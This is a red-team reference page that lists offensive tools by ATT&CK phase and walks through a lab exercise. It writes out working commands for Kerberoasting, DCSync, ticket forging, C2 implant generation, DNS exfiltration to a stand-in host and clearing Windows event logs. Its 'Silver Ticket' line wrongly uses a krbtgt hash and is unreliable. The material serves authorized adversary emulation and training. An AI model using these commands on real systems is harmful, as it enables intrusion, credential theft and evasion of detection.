---
title: "Red Team — Offensive Security Toolkit"
linkTitle: "Offensive Toolkit"
weight: 10
description: "Red Team tools, frameworks, and methodologies organized by ATT&CK phase. Covers C2, initial access, lateral movement, persistence, and evasion."
---

Red Teaming simulates **real-world adversaries** to test detection and response capabilities. This section catalogs tools by ATT&CK phase with operational guidance.

---

## Tool Categories by ATT&CK Phase

```
┌────────────────────────────────────────────────────────────────────────────────┐
│                         RED TEAM OPERATIONAL FLOW                              │
├────────────────────────────────────────────────────────────────────────────────┤
│                                                                                │
│  RECON → WEAPONIZE → DELIVER → EXPLOIT → INSTALL → C2 → ACTIONS → EXFIL        │
│    │         │         │         │        │      │       │         │           │
│    ▼         ▼         ▼         ▼        ▼      ▼       ▼         ▼           │
│  OSINT    Payload   Phishing  Exploit  Implant C2      Lateral   Collection    │
│  Tools    Gen       /Web      Kits     /Agent Frame   Movement  /Exfil         │
│                                                                                │
└────────────────────────────────────────────────────────────────────────────────┘
```

---

## 1. Reconnaissance & OSINT

| Tool | Purpose | Platform | Key Features |
|------|---------|----------|--------------|
| **Amass** | External asset discovery | Linux/macOS/Win | DNS enum, ASN, certificate transparency |
| **Subfinder** | Subdomain enumeration | Linux/macOS/Win | Passive sources, fast, Golang |
| **Masscan** | Internet-scale port scan | Linux/macOS/Win | 10M+ pps, ZMap-compatible |
| **Nmap** | Port/service/version scan | All | NSE scripts, vuln detection |
| **Shodan/Censys/FOFA** | Internet asset search | Web/API | Banner grab, vuln tags, SSL certs |
| **theHarvester** | Email/domain OSINT | Linux/macOS/Win | Multiple sources, LinkedIn, GitHub |
| **SpiderFoot** | Automated OSINT | Linux/macOS/Win | 200+ modules, graph visualization |
| **Recon-ng** | Modular recon framework | Linux/macOS | Marketplace, DB-backed |

### Quick Commands
```bash
# Subdomain enum
subfinder -d target.com -o subs.txt -silent
amass enum -passive -d target.com -o amass.txt

# Port scan (fast)
masscan -p1-65535 --rate=10000 -oG masscan.gnmap target.com

# Service detection
nmap -sS -sV -sC -T4 -iL subs.txt -oA nmap-results

# Certificate transparency
curl -s "https://crt.sh/?q=%25.target.com&output=json" | jq -r '.[].name_value' | sort -u
```

---

## 2. Initial Access

### Phishing & Social Engineering
| Tool | Purpose | Notes |
|------|---------|-------|
| **Gophish** | Phishing framework | Campaign management, tracking, templates |
| **King Phisher** | Phishing campaign tool | GUI, SPF/DKIM testing, credential capture |
| **Evilginx2** | MITM phishing (2FA bypass) | Session cookie capture, proxy |
| **Modlishka** | Reverse proxy phishing | 2FA bypass, credential relay |
| **GoPhish + Evilginx** | Combined | Full campaign + 2FA bypass |

### Web Application Exploitation
| Tool | Purpose | Category |
|------|---------|----------|
| **SQLMap** | SQL injection automation | Database |
| **XSStrike** | XSS detection/exploitation | Client-side |
| **NoSQLMap** | NoSQL injection | Database |
| **Commix** | Command injection | OS command |
| **XSStrike** | XSS scanner | Client-side |
| **DalFox** | XSS scanner (Go) | Fast, parameter analysis |
| **FFUF** | Web fuzzing | Content discovery |
| **Feroxbuster** | Directory enumeration | Rust, fast |

### Exploit Frameworks
| Tool | Purpose | Platform |
|------|---------|----------|
| **Metasploit Framework** | Exploit dev, payload gen, post-exploit | All |
| **ExploitDB / SearchSploit** | Exploit database | CLI |
| **Nuclei** | Vulnerability scanner (YAML templates) | All |
| **POC-EXP** | Chinese exploit collection | GitHub |

---

## 3. Command & Control (C2) Frameworks

| Framework | Language | Implant | Features | Detection Difficulty |
|-----------|----------|---------|----------|---------------------|
| **Cobalt Strike** | C/ASM | Beacon | Malleable C2, BOF, sleep mask | High (commercial) |
| **Sliver** | Go | Sliver | Multi-protocol, armory, aliases | Medium-High |
| **Havoc** | C/Go | Demon | Modern UI, BOF, sleep obfuscation | High |
| **Mythic** | Go/Python | Various | Modular, containerized, plugin arch | Medium |
| **Empire/Starkiller** | PowerShell/C# | Empire | PowerShell agents, GUI | Medium |
| **Brute Ratel** | C/ASM | Badger | Evasion-focused, direct syscalls | High |
| **PoshC2** | Python/C# | Posh | Python server, PowerShell/C# agents | Medium |

### C2 Protocol Comparison
| Protocol | Covertness | Reliability | Throughput | Common Use |
|----------|------------|-------------|------------|------------|
| **HTTPS** | Medium | High | High | Standard, blends in |
| **DNS** | High | Low | Very Low | Highly restricted egress |
| **WebSocket** | Medium | High | High | Modern apps, bypass proxies |
| **gRPC** | Medium | High | High | Internal services, binary |
| **Custom TCP/UDP** | Low | High | High | Internal, high bandwidth |

### Sliver Quick Start
```bash
# Server
sliver-server daemon --foreground

# Client
sliver-client

# Generate implant
generate --mtls example.com --save /tmp/implant.exe --os windows --arch amd64 --format exe

# Staged delivery (HTTP)
stage-listener --url https://example.com --profile default

# Armory (BOF-style)
armory install https://github.com/sliverarmory/armory
```

### Havoc Quick Start
```bash
# Team server
./havoc server --profile profiles/havoc.yaotl -v

# Client (GUI)
./havoc client

# Generate Demon implant
# GUI: Listeners → Add → HTTPS → Generate Payload
# CLI: ./havoc payload --listener https --os windows --arch x64 --format exe
```

---

## 4. Post-Exploitation & Lateral Movement

### Credential Access
| Tool | Technique | Platform |
|------|-----------|----------|
| **Mimikatz** | LSASS dump, pass-the-hash, tickets | Windows |
| **Rubeus** | Kerberos abuse (AS-REQ, TGT, S4U) | Windows |
| **Impacket** | WMI, SMB, DCOM, Kerberos, LDAP | Cross-platform |
| **CrackMapExec** | SMB/WinRM/LDAP enumeration & exec | Cross-platform |
| **LaZagne** | Credential harvesting (browsers, WiFi, DB) | Cross-platform |
| **SharpDPAPI** | DPAPI extraction | Windows |
| **DonPAPI** | DPAPI domain backup keys | Windows |

### Lateral Movement
| Tool | Protocol/Method | Notes |
|------|-----------------|-------|
| **Impacket (psexec, wmiexec, smbexec, atexec)** | SMB/WMI | Classic, noisy |
| **CrackMapExec** | SMB/WinRM/LDAP | Batch execution |
| **Rubeus** | Kerberos delegation | Constrained/unconstrained |
| **SharpMove** | COM/DCOM/WMI | Fileless options |
| **RemotePotato0** | RPC/NTLM relay | Printer bug, RPC |
| **PetitPotam** | NTLM relay to AD CS | Coerce auth |
| **ShadowCoerce** | RPC coercion | Multiple vectors |

### Persistence
| Technique | Tools | MITRE |
|-----------|-------|-------|
| **Scheduled Tasks** | `schtasks`, `at`, SharpTask | T1053.005 |
| **Services** | `sc create`, SharpSC | T1543.003 |
| **Registry Run Keys** | `reg add`, SharpPersist | T1547.001 |
| **WMI Event Subscription** | `wmic`, SharpWMI | T1546.003 |
| **COM Hijacking** | SharpCOM | T1546.015 |
| **AppInit_DLLs** | Registry + DLL | T1546.010 |
| **SSH Keys** | `ssh-copy-id`, authorized_keys | T1098.004 |
| **Container/Cloud** | K8s admission webhooks, AWS IAM keys | T1525, T1098 |

---

## 5. Evasion & Defense Bypass

| Category | Tools | Techniques |
|----------|-------|------------|
| **AV/EDR Bypass** | **ScareCrow**, **Donut**, **Caesar**, **GoShellcode** | Shellcode execution, unhooking, direct syscalls |
| **AMSI Bypass** | `amsi.dll` patch, `AmsiScanBuffer` hook | PowerShell, .NET assemblies |
| **ETW Bypass** | `EtwEventWrite` patch, `ntdll` patch | Logging evasion |
| **PPL Bypass** | PPLdump, `Mimikatz` driver | Protected Process Light |
| **Obfuscation** | **Invoke-Obfuscation**, **PSObfuscate**, **Chimera** | PowerShell, C#, Go |
| **Living Off the Land** | LOLBAS, GTFOBins | Signed binaries, no custom tools |

### Modern Evasion (2024)
```csharp
// Direct syscalls (C#) - bypass userland hooks
// Using DInvoke or SysWhispers3
var ntdll = DInvoke.DynamicInvoke.Generic.GetPebLdrModuleEntry("ntdll.dll");
var ntAllocateVirtualMemory = DInvoke.DynamicInvoke.Generic.GetExportAddress(ntdll, "NtAllocateVirtualMemory");
// Call via indirect syscall
```

```go
// Go: gobfuscate + garble + direct syscalls (golang.org/x/sys/windows)
// Compile: garble -literals -tiny -seed=random build -ldflags="-H=windowsgui" .
```

---

## 6. Exfiltration & Collection

| Tool | Method | Notes |
|------|--------|-------|
| **Rclone** | Cloud storage (S3, Azure, GCP, Dropbox) | Encrypts, multi-threaded |
| **MegaCMD** | MEGA.nz | 20GB free, encrypted |
| **Dropbox-Uploader** | Dropbox | Bash script |
| **Exfiltration-over-DNS** | `dnscat2`, `iodine` | Covert, slow |
| **Steganography** | `steghide`, `openstego` | Hide in images/audio |
| **Archive + Split** | `7z`, `split`, `gpg` | Chunk + encrypt |

---

## Red Team Infrastructure (OpSec)

```
┌─────────────────────────────────────────────────────────────────┐
│                    RED TEAM INFRASTRUCTURE                      │
├─────────────────────────────────────────────────────────────────┤
│                                                                 │
│  OPERATOR → [VPN/SSH] → JUMP BOX → [SSH] → TEAM SERVER          │
│             (Anonymize)      (No tools)    (C2 Only)            │
│                                                                 │
│  TEAM SERVER → [HTTPS/DNS] → REDIRECTORS → TARGET               │
│     (C2)      (Malleable)  (Nginx/HAProxy) (Victim)             │
│                                                                 │
│  REDIRECTORS:                                                   │
│  ┌─────────────┐  ┌─────────────┐  ┌─────────────┐              │
│  │  HTTP/S     │  │  DNS        │  │  Custom     │              │
│  │  (Nginx)    │  │  (dnstt)    │  │  (gRPC)     │              │
│  └─────────────┘  └─────────────┘  └─────────────┘              │
│       │               │               │                         │
│       └───────────────┼───────────────┘                         │
│                       ▼                                         │
│              DOMAIN FRONTING / CDN                              │
│              (Cloudflare, CloudFront, Fastly)                   │
│                                                                 │
└─────────────────────────────────────────────────────────────────┘
```

### Redirector Setup (Nginx)
```nginx
# /etc/nginx/sites-available/redirector
server {
    listen 443 ssl http2;
    server_name c2.example.com;

    ssl_certificate /etc/ssl/certs/c2.example.com.crt;
    ssl_certificate_key /etc/ssl/private/c2.example.com.key;

    # Malleable C2 profile matching
    location / {
        proxy_pass https://team-server.internal:443;
        proxy_set_header Host $host;
        proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
        
        # Strip/rewrite headers per profile
        proxy_hide_header Server;
        proxy_hide_header X-Powered-By;
    }

    # Health check (return 200 for CDN)
    location /health {
        return 200 "OK";
    }
}
```

---

## Red Team Methodology

### 1. Planning & Rules of Engagement
```markdown
# ROE Template
- **Scope**: IP ranges, domains, systems, excluded assets
- **Time Windows**: Testing hours, blackout periods
- **Communication**: Emergency contacts, daily sync, status channel
- **Data Handling**: PII capture policy, exfil simulation only
- **Persistence**: Cleanup requirements, artifact removal
- **Reporting**: Format, timeline, evidence retention
```

### 2. Threat Emulation (Not Pen Test)
| Pen Test | Red Team / Adversary Emulation |
|----------|-------------------------------|
| Find *all* vulns | Emulate *specific* threat actor |
| Time-boxed (1-2 weeks) | Extended (weeks-months) |
| Broad coverage | Deep, targeted |
| Report findings | Improve detection/response |
| Compliance-driven | Risk-driven |

### 3. ATT&CK-Based Emulation Plans
```yaml
# Example: Emulate APT29 (Cozy Bear)
threat_actor: "APT29"
objectives:
  - Initial Access: Spearphishing Link (T1566.002)
  - Execution: PowerShell (T1059.001), WMI (T1047)
  - Persistence: WMI Event Subscription (T1546.003)
  - Privilege Escalation: Domain Policy Modification (T1484.002)
  - Defense Evasion: Modify Registry (T1112), Indicator Removal (T1070)
  - Credential Access: LSASS Memory (T1003.001), DCSync (T1003.006)
  - Discovery: Permission Groups (T1069.002), Network Share (T1135)
  - Lateral Movement: Pass the Hash (T1550.002), SMB (T1021.002)
  - Collection: Data from Local System (T1005), Email (T1114)
  - Exfiltration: Exfiltration Over C2 Channel (T1041)
tools:
  - Cobalt Strike / Sliver
  - Rubeus, Mimikatz, Impacket
  - Custom BOFs for specific techniques
detection_validation:
  - Each technique → Sigma rule → SIEM alert
  - Gap analysis → New detection rules
```

---

## Practical Lab: Red Team Exercise

### Scenario
**Target**: Internal web app (PHP/Laravel) + AD domain
**Goal**: Domain Admin → Exfiltrate "crown jewel" database
**Constraints**: No DoS, no destructive actions, simulate exfil only

### Phase 1: Recon
```bash
# External
amass enum -passive -d corp.example.com
subfinder -d corp.example.com
nmap -sS -T4 --top-ports 1000 -iL subs.txt

# Internal (after VPN/foothold)
nmap -sn 10.0.0.0/16  # Host discovery
nmap -sS -sV -p 80,443,8080,8443,3306,5432,1433,3389,5985,445,135,139,88,389,636,3268,3269 10.0.0.0/16
```

### Phase 2: Initial Access
```bash
# Phishing (Gophish + Evilginx2)
# 1. Clone OWA login page
# 2. Configure Evilginx2 phishlet for O365
# 3. Send via Gophish campaign
# 4. Capture session cookies → bypass MFA

# OR: Web app exploit
sqlmap -u "https://app.corp.example.com/search?q=test" --batch --dbs
nuclei -u https://app.corp.example.com -t cves/ -t vulnerabilities/
```

### Phase 3: Foothold → Domain User
```bash
# Webshell upload (if RCE)
# OR: Valid credentials from phishing

# Enumerate from domain user
crackmapexec smb 10.0.0.0/16 -u user -p 'pass' --shares
crackmapexec ldap 10.0.0.0/16 -u user -p 'pass' --users --groups
bloodhound-python -u user -p 'pass' -ns 10.0.1.10 -d corp.example.com -c all
```

### Phase 4: Privilege Escalation
```bash
# Kerberoasting
GetUserSPNs.py corp.example.com/user:pass -request -outputfile hashes.kerberoast
hashcat -m 13100 hashes.kerberoast /usr/share/wordlists/rockyou.txt

# AS-REP Roasting
GetNPUsers.py corp.example.com/ -usersfile users.txt -format hashcat -outputfile hashes.asrep

# PrintNightmare / PetitPotam / ShadowCoerce (if unpatched)
# Coerce DC auth → NTLM relay → AD CS → Domain Admin
```

### Phase 5: Lateral Movement → Domain Admin
```bash
# DCSync (requires DA or equivalent)
secretsdump.py corp.example.com/da_user:pass@dc01 -just-dc

# Or: Silver Ticket (if service account hash)
ticketer.py -nthash <krbtgt_hash> -domain corp.example.com -domain-sid <SID> -spn cifs/dc01.corp.example.com

# Golden Ticket (if krbtgt)
ticketer.py -nthash <krbtgt_hash> -domain corp.example.com -domain-sid <SID> -user-id 500
```

### Phase 6: Exfiltration (Simulated)
```bash
# Stage data
# Compress + encrypt
7z a -mx=9 -p'StrongPass123!' -mem=AES256 crown_jewel.7z /path/to/db

# Exfil via C2 (Sliver)
sliver > download crown_jewel.7z

# OR: DNS exfil (dnscat2)
# Server: dnscat2-server -e open -c "domain=exfil.example.com"
# Client: dnscat2 exfil.example.com
```

### Phase 7: Cleanup & Reporting
```bash
# Remove implants, scheduled tasks, services
# Clear event logs (selective)
wevtutil cl Security
wevtutil cl System

# Generate report: ATT&CK mapping, detection gaps, recommendations
```

---

## Red Team Tooling Matrix (Quick Reference)

| Category | Primary | Alternative | Learning Resource |
|----------|---------|-------------|-------------------|
| **C2** | Sliver (free) / Havoc | Cobalt Strike, Mythic | Sliver docs, Havoc wiki |
| **Recon** | Amass + Subfinder | Recon-ng, SpiderFoot | OSINT Framework |
| **Phishing** | Gophish + Evilginx2 | King Phisher, Modlishka | Gophish docs, Evilginx2 masterclass |
| **Web App** | Nuclei + FFUF | Burp Suite, SQLMap | Nuclei templates, PortSwigger Academy |
| **AD/Windows** | Impacket + CrackMapExec | BloodHound, Rubeus | ADSecurity.org, BloodHound book |
| **Evasion** | Donut + ScareCrow | Caesar, GoShellcode | Maldev Academy, Red Team Notes |
| **Exfil** | Rclone + C2 built-in | dnscat2, MegaCMD | C2 framework docs |

---

## Next Steps

- **[Blue Team Tools →](/cybersecurity/blue-team/tools/)** — Detect what Red Team does
- **[Purple Team →](/cybersecurity/purple-team/)** — Collaborate on detection validation
- **[Fundamentals →](/cybersecurity/fundamentals/)** — Theory behind techniques
- **[Security Distros →](/cybersecurity/distros/)** — Platforms with tools pre-installed